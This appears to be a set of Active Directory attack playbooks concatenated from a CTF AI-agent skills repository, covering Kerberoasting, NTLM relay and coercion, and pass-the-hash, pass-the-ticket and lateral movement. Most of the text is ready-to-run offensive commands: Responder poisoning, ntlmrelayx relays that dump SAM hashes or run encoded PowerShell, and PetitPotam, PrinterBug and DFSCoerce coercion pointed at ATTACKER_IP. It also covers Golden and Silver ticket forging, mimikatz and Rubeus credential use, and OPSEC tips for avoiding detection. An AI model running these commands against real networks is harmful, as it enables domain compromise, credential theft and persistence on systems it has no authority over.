targetedKerberoast.py -v -d corp.local -u jdoe -p 'Passw0rd!'    # ShutdownRepo tool, automates set+roast+restore
# or manually with bloodyAD / PowerView:
bloodyAD -d corp.local -u jdoe -p 'Passw0rd!' --host DC_IP set object victimuser servicePrincipalName -v "fake/svc"
# ... impacket-GetUserSPNs -request-user victimuser ...
bloodyAD -d corp.local -u jdoe -p 'Passw0rd!' --host DC_IP set object victimuser servicePrincipalName   # clear
```

Hash format reference (identify before choosing the mode):
```
$krb5tgs$23$*user$REALM$spn*$...   → etype 23 RC4-HMAC   → hashcat -m 13100
$krb5tgs$17$...                    → etype 17 AES128     → hashcat -m 19600
$krb5tgs$18$...                    → etype 18 AES256     → hashcat -m 19700
```

## Branching logic
- Ticket etype 23 (RC4, `$krb5tgs$23$`) -> mode 13100, fast to crack.
- Ticket etype 17/18 (AES) -> mode 19600/19700, much slower; prioritize RC4 targets first.
- Cracked a service account -> treat as new owned principal; re-run BloodHound and check for local admin / delegation.
- `krbtgt` itself has an SPN but is uncrackable in practice — ignore it, it's the golden-ticket key not a roast target.
- No SPN accounts but you have write over a user -> targeted kerberoasting.

OPSEC / detection notes:
- Each request generates DC Event 4769 (TGS requested); RC4-requested tickets for user accounts are a classic detection signal.
- Rubeus `/tgtdeleg` and `/rc4opsec` reduce noise by avoiding forced downgrades and honeypot (fake-SPN) accounts.
- Prefer targeting a single high-value account (`-request-user`) over dumping every SPN.

## Common pitfalls
- Clock skew -> `KRB_AP_ERR_SKEW`; sync time to the DC (`ntpdate`/`faketime`) before requesting.
- Requesting all SPNs is noisy (Event 4769 flood); prefer `-request-user` for one high-value target.
- `machine$` accounts have SPNs but 120-char random passwords — never crackable; skip computer accounts.
- If accounts only support AES, do not assume "safe" — still attempt; also consider Rubeus `/tgtdeleg` to avoid downgrade detection.
- Output file must be hashcat format; impacket defaults to hashcat, but verify the `$krb5tgs$` prefix.

## Proof / verification
- Cracked hash yields plaintext: `hashcat -m 13100 kerb.hashes --show`.
- Validate the recovered password: `nxc smb DC_IP -u svc_sql -p 'CrackedPass'` (look for `[+]` / `(Pwn3d!)`).

## Cross-references
- `ad-enum-bloodhound.md` — find SPN accounts and confirm privileges of cracked account.
- `asreproasting.md` — the no-preauth sibling attack when no creds/SPNs.
- `dcsync-dump.md` — if the cracked account has replication rights.
- `pth-ptt-lateral.md` — reuse the recovered password/hash to move laterally.

## Credible sources
- https://www.thehacker.recipes/ad/movement/kerberos/kerberoast
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/kerberoast.html
- https://www.netexec.wiki/ldap-protocol/kerberoasting
- https://hashcat.net/wiki/doku.php?id=example_hashes
- https://github.com/GhostPack/Rubeus#kerberoast

## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/ntlm-relay-coerce.md

---
name: ntlm-relay-coerce
category: active-directory
triggers: ["ntlm relay", "ntlmrelayx", "responder", "PetitPotam", "coercer", "printerbug", "dfscoerce", "SMB signing", "RBCD", "ESC8", "relay to LDAP", "relay to ADCS", "CVE-2019-1040", "poisoning"]
tools: ["impacket-ntlmrelayx", "Responder", "PetitPotam", "coercer", "printerbug.py", "dfscoerce", "netexec/nxc", "mssqlrelayx"]
priority: high
description: Capture or coerce NTLM authentication and relay it to SMB, LDAP, or ADCS to gain code execution, RBCD, or a certificate for privilege escalation.
---
# NTLM Relay and Authentication Coercion

## Trigger context
NTLM authentication can be relayed to another service when message signing is not enforced. Combine passive capture (Responder poisoning LLMNR/NBT-NS/mDNS) or active coercion (PetitPotam/PrinterBug/DFSCoerce forcing a victim — often a DC — to authenticate to you) with `ntlmrelayx` to reach a target that trusts the relayed identity.

## Objective
Relay a coerced/captured NTLM auth to a valuable target:
- Relay to **SMB** (signing off) -> dump SAM / exec / SOCKS shell.
- Relay to **LDAP(S)** -> configure RBCD or add a computer -> takeover.
- Relay to **ADCS HTTP** (ESC8) -> obtain a certificate for the victim (usually a DC) -> full domain.

## Methodology (decision tree)
```
Is SMB signing REQUIRED on candidate targets?  (nxc smb --gen-relay-list)
├── NO on member hosts → relay to smb:// → SAM dump / -i shell / SOCKS
├── DC signing on, but LDAP channel binding OFF → relay to ldap:// → RBCD / add computer
└── ADCS Web Enrollment present (http, no EPA) → relay to http://CA/certsrv (ESC8) → cert → auth as DC
How do you get the auth to relay?
├── Passive: Responder poisons name resolution (wait for a mistyped share / broadcast)
└── Active: coerce a specific victim → PetitPotam / printerbug / dfscoerce → point it at ntlmrelayx
```

## Commands & payloads
```bash
# --- 0. Find relayable targets (SMB signing NOT required) ---
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt
nxc smb 10.10.10.0/24                      # read the "signing:False" column
nxc ldap DC_IP -M ldap-checker             # check LDAP signing / channel binding

# --- 1. Configure Responder to free ports 445/80 for ntlmrelayx ---
sed -i 's/SMB = On/SMB = Off/' /usr/share/responder/Responder.conf
sed -i 's/HTTP = On/HTTP = Off/' /usr/share/responder/Responder.conf
responder -I eth0 -dwv                       # passive poisoning (LLMNR/NBT-NS/mDNS)

# --- 2a. Relay to SMB: dump SAM / interactive / SOCKS ---
impacket-ntlmrelayx -tf relay_targets.txt -smb2support            # default: dump SAM+LSA
impacket-ntlmrelayx -t smb://10.10.10.20 -smb2support -i          # interactive SMB shell on :11000
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -socks     # queue sessions, use with proxychains
impacket-ntlmrelayx -t smb://10.10.10.20 -smb2support -c 'powershell -enc <b64>'   # command exec

# --- 2b. Relay to LDAP: RBCD (needs a computer account you control) ---
impacket-ntlmrelayx -t ldap://DC_IP --delegate-access --no-dump --escalate-user ATTACKERPC$
impacket-ntlmrelayx -t ldap://DC_IP --add-computer ATTACK$ --no-dump   # create a machine account first

# --- 2c. Relay to ADCS Web Enrollment (ESC8) -> cert for the coerced victim ---
impacket-ntlmrelayx -t http://CA_HOST/certsrv/certfnsh.asp -smb2support \
    --adcs --template DomainController      # use 'Machine'/'User' template as appropriate

# --- 3. Coerce a victim (point its auth at YOUR relay IP) ---
# PetitPotam (MS-EFSRPC) — often works unauthenticated pre-patch
python3 PetitPotam.py -u jdoe -p 'Passw0rd!' -d corp.local ATTACKER_IP DC_IP
python3 PetitPotam.py ATTACKER_IP DC_IP     # anonymous attempt

# PrinterBug (MS-RPRN spooler)
python3 printerbug.py corp.local/jdoe:'Passw0rd!'@DC_IP ATTACKER_IP

# DFSCoerce (MS-DFSNM)
python3 dfscoerce.py -u jdoe -p 'Passw0rd!' -d corp.local ATTACKER_IP DC_IP

# Coercer (multi-protocol, tries many RPC methods)
coercer coerce -u jdoe -p 'Passw0rd!' -d corp.local -l ATTACKER_IP -t DC_IP

# --- CVE-2019-1040: strip MIC to enable cross-protocol relay ---
impacket-ntlmrelayx -t ldap://DC_IP --remove-mic --delegate-access --escalate-user ATTACK$ -smb2support
```

Windows equivalents / notes: `Inveigh` replaces Responder; `SpoolSample.exe` / `Petitpotam.exe` for coercion. Relaying itself is easiest from Linux/impacket.

## Branching logic
- Coerced DC + ADCS present -> **ESC8** is the cleanest path: relay to `certsrv`, get a DC cert, then `certipy auth -pfx dc.pfx` -> DCSync (see adcs-esc + dcsync-dump).
- No ADCS -> relay to LDAP for **RBCD**: give a computer you control delegation over the victim, then request a service ticket as any user (see pth-ptt-lateral S4U).
- Target is a workstation with signing off -> relay to SMB for SAM dump / shell.
- DRSUAPI note: you cannot relay to DCSync directly (DRSUAPI always signs) unless the target is Zerologon-vulnerable.

## Common pitfalls
- Free the ports: Responder's SMB/HTTP must be OFF or `ntlmrelayx` can't bind 445/80.
- You cannot relay auth back to the SAME host it came from (reflection is patched, MS08-068/CVE-2019-1384).
- LDAP relay for RBCD requires signing/channel-binding to be OFF on LDAP; modern DCs may enforce LDAPS channel binding.
- RBCD needs a controlled computer account (`--add-computer`) — blocked if `ms-DS-MachineAccountQuota = 0`; then use an existing owned machine.
- Coercion needs the victim to reach YOU on 445 — check firewall/routing.
- `-smb2support` is required against modern Windows or the SMB relay fails silently.

SOCKS workflow (queue relayed sessions, then reuse them):
```bash
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -socks
# in the ntlmrelayx console: 'socks' lists active sessions
proxychains impacket-secretsdump corp.local/victim@10.10.10.20 -no-pass   # reuse via SOCKS
proxychains nxc smb 10.10.10.20 -u victim -p '' --sam
```

OPSEC / detection notes:
- Responder poisoning is broadcast-visible and easily detected by canary/name-resolution honeypots.
- Coercion generates auth from the victim (e.g. DC$) to your host — anomalous machine-account SMB egress.
- Prefer targeted coercion (one victim) over broad Responder poisoning when stealth matters.

## Proof / verification
- SMB relay success: ntlmrelayx prints `[*] Authenticating against smb://... SUCCEED` and dumps SAM hashes.
- LDAP/RBCD: `msDS-AllowedToActOnBehalfOfOtherIdentity` set on the victim (verify with `nxc ldap ... -M ...` or bloodyAD).
- ESC8: a `.pfx` written; then `certipy auth -pfx dc.pfx` returns an NT hash / TGT for the machine account.

## Cross-references
- `adcs-esc.md` — ESC8 relay-to-ADCS full chain.
- `dcsync-dump.md` — cash out a DC certificate / RBCD into replication.
- `pth-ptt-lateral.md` — S4U / RBCD ticket abuse and using dumped hashes.
- `ad-enum-bloodhound.md` — identify signing-off hosts and coercion targets.

## Credible sources
- https://www.thehacker.recipes/ad/movement/ntlm/relay
- https://en.hackndo.com/ntlm-relay/
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/printers-spooler-service-abuse.html
- https://github.com/topotam/PetitPotam
- https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py

## Source: Salman0x01-ctf-ai-agent-skills/instructions/active-directory/pth-ptt-lateral.md

---
name: pth-ptt-lateral
category: active-directory
triggers: ["pass the hash", "pth", "pass the ticket", "ptt", "overpass the hash", "pass the key", "golden ticket", "silver ticket", "wmiexec", "psexec", "evil-winrm", "ccache", "KRB5CCNAME", "S4U", "lateral movement"]
tools: ["netexec/nxc", "impacket-wmiexec", "impacket-psexec", "impacket-smbexec", "evil-winrm", "impacket-getTGT", "impacket-ticketer", "impacket-getST", "mimikatz", "Rubeus"]
priority: high
description: Reuse recovered NT hashes and Kerberos tickets to move laterally (PtH, OPtH, PtT) and forge Golden/Silver/S4U tickets for persistence and privilege escalation.
---
# Pass-the-Hash / Pass-the-Ticket / Lateral Movement

## Trigger context
You have credential material short of a plaintext password: an NT hash (from dump/DCSync/roast), a Kerberos AES key, or a `.ccache`/`.kirbi` ticket. NTLM and Kerberos both accept these without the cleartext, so you can authenticate, execute, and pivot. Also covers forging tickets once you own `krbtgt` (Golden) or a service account (Silver), and S4U/RBCD abuse.

## Objective
Turn a hash/ticket into remote code execution on target hosts, escalate via delegation, and establish forged-ticket persistence.

## Methodology (decision tree)
```
What do you hold?
├── NT hash → PtH: nxc/wmiexec/psexec -H hash   (works where the account is local admin)
│             └── want Kerberos? Overpass-the-Hash: getTGT -hashes → ccache → PtT
├── AES key → Pass-the-Key: getTGT -aesKey → ccache
├── .ccache / .kirbi → PtT: KRB5CCNAME=t.ccache <tool> -k -no-pass
├── krbtgt hash + domain SID → Golden Ticket (impersonate anyone, incl. non-existent admin)
├── service acct hash + SPN → Silver Ticket (forge TGS for one service, no DC contact)
└── delegation rights (RBCD / constrained) → getST S4U → impersonate a user to a service
Where to land? nxc confirms (Pwn3d!) → pick exec channel (wmi/psexec/winrm/smbexec)
```

## Commands & payloads
```bash
# --- Pass-the-Hash: validate then execute ---
nxc smb 10.10.10.0/24 -u Administrator -H NTHASH               # sweep; (Pwn3d!) = local admin
nxc smb TARGET -u Administrator -H NTHASH -x 'whoami'          # command exec
impacket-wmiexec -hashes :NTHASH corp.local/Administrator@TARGET      # semi-interactive, stealthy
impacket-psexec  -hashes :NTHASH corp.local/Administrator@TARGET      # SYSTEM, drops service (loud)
impacket-smbexec -hashes :NTHASH corp.local/Administrator@TARGET      # no file drop
evil-winrm -i TARGET -u Administrator -H NTHASH                        # if WinRM (5985) open

# --- Overpass-the-Hash / Pass-the-Key: hash/AES → Kerberos TGT ---
impacket-getTGT -hashes :NTHASH corp.local/jdoe -dc-ip DC_IP           # → jdoe.ccache
impacket-getTGT -aesKey AES256KEY corp.local/jdoe -dc-ip DC_IP
export KRB5CCNAME=jdoe.ccache
nxc smb DC_HOST_FQDN -k --use-kcache                                   # use the ticket
impacket-wmiexec -k -no-pass corp.local/jdoe@DC_HOST_FQDN

# --- Pass-the-Ticket (already have a ccache/kirbi) ---
export KRB5CCNAME=/path/ticket.ccache
impacket-psexec -k -no-pass corp.local/Administrator@DC_HOST_FQDN
# convert .kirbi ↔ .ccache
impacket-ticketConverter ticket.kirbi ticket.ccache

# --- Golden Ticket (own krbtgt hash + domain SID) ---
impacket-ticketer -nthash KRBTGT_NTHASH -domain-sid S-1-5-21-... -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@DC_HOST_FQDN

# --- Silver Ticket (own a service acct hash; forge TGS for one SPN, no DC needed) ---
impacket-ticketer -nthash SVC_NTHASH -domain-sid S-1-5-21-... -domain corp.local \
    -spn cifs/host.corp.local Administrator

# --- RBCD / Constrained delegation abuse (S4U) ---
impacket-getST -spn cifs/target.corp.local -impersonate Administrator \
    -hashes :ATTACKER_COMPUTER_HASH corp.local/ATTACK$ -dc-ip DC_IP
export KRB5CCNAME=Administrator@cifs_target.corp.local@CORP.LOCAL.ccache
impacket-wmiexec -k -no-pass corp.local/Administrator@target.corp.local
```

Windows equivalents:
```powershell
# Mimikatz PtH (spawns process with injected hash)
mimikatz # sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:NTHASH /run:cmd.exe
# Rubeus OPtH / PtT
Rubeus.exe asktgt /user:jdoe /rc4:NTHASH /ptt
Rubeus.exe ptt /ticket:ticket.kirbi
Rubeus.exe golden /rc4:KRBTGT_HASH /user:Administrator /domain:corp.local /sid:S-1-5-21-... /ptt
Rubeus.exe s4u /user:ATTACK$ /rc4:HASH /impersonateuser:Administrator /msdsspn:cifs/target /ptt
```

Exec-channel selection cheat sheet:
```
Port 445 SMB, local admin   → wmiexec (quiet) / smbexec / atexec / psexec (SYSTEM, loud)
Port 5985/5986 WinRM        → evil-winrm (-H hash or -k ccache) — most interactive
MSSQL (1433), db creds      → mssqlclient -windows-auth → xp_cmdshell / relay
DCOM only                   → dcomexec.py
Kerberos-only environment   → any impacket tool with -k -no-pass + KRB5CCNAME
```

Verifying/inspecting tickets:
```bash
export KRB5CCNAME=t.ccache && nxc smb DC_HOST_FQDN -k --use-kcache   # validate a ticket works
impacket-describeTicket t.ccache                                     # show flags/lifetime/etype
```

## Branching logic
- Local-admin PtH fails on modern hosts for LOCAL accounts (UAC remote restriction / LocalAccountTokenFilterPolicy) — use a DOMAIN admin account instead, or the built-in RID-500 which is exempt.
- Only WinRM open -> `evil-winrm`; only SMB -> wmiexec/psexec/smbexec.
- AES-only environment or want stealth -> prefer Kerberos (OPtH/PtT) over NTLM PtH (NTLM auth is more heavily monitored).
- Own `krbtgt` -> Golden Ticket = domain persistence (survives password changes of others). Own a service hash only -> Silver Ticket (scoped, offline, no DC logs).
- Have `AllowedToDelegate`/RBCD write -> S4U (`getST -impersonate`) to become any user against that service.

## Common pitfalls
- Kerberos requires the target's FQDN, not IP (`@DC_HOST_FQDN`), and correct DNS + clock (skew -> KRB_AP_ERR_SKEW).
- `-hashes` format is `LMHASH:NTHASH`; use `:NTHASH` (empty LM) — a bad LM half breaks some tools.
- Golden/Silver need the correct **domain SID** (from `impacket-lookupsid` or `nxc --rid-brute`), not a user SID.
- Silver tickets: SPN class must match the service you target (cifs, http, mssqlsvc, host); wrong SPN = access denied.
- psexec is noisy (creates a service, Event 7045) and often flagged — prefer wmiexec/atexec for quiet exec.
- Ticket file env var must be exported (`export KRB5CCNAME=...`) in the SAME shell that runs the tool.
- Machine account `$` names and passwords are case/format sensitive; keep the trailing `$`.

## Proof / verification
- `nxc smb TARGET -u user -H NTHASH` -> `[+] ... (Pwn3d!)`.
- Exec channel returns a shell / command output (`whoami` -> `nt authority\system` or the target user).
- `klist` (or `KRB5CCNAME` + tool success) confirms a usable ticket.

## Cross-references
- `dcsync-dump.md` — source of NT hashes and the `krbtgt` key for Golden Tickets.
- `kerberoasting.md` / `asreproasting.md` — provide service/user hashes to reuse.
- `adcs-esc.md` — `certipy auth` emits a `.ccache` for Pass-the-Ticket.
- `ntlm-relay-coerce.md` — RBCD setup that this file's S4U step abuses.
- `ad-enum-bloodhound.md` — map which hosts an owned account can reach.

## Credible sources
- https://www.thehacker.recipes/ad/movement/ntlm/pth
- https://www.thehacker.recipes/ad/movement/kerberos/ptt
- https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/pass-the-ticket.html
- https://www.netexec.wiki/smb-protocol/authentication/checking-credentials-domain
- https://github.com/fortra/impacket/blob/master/examples/getST.py
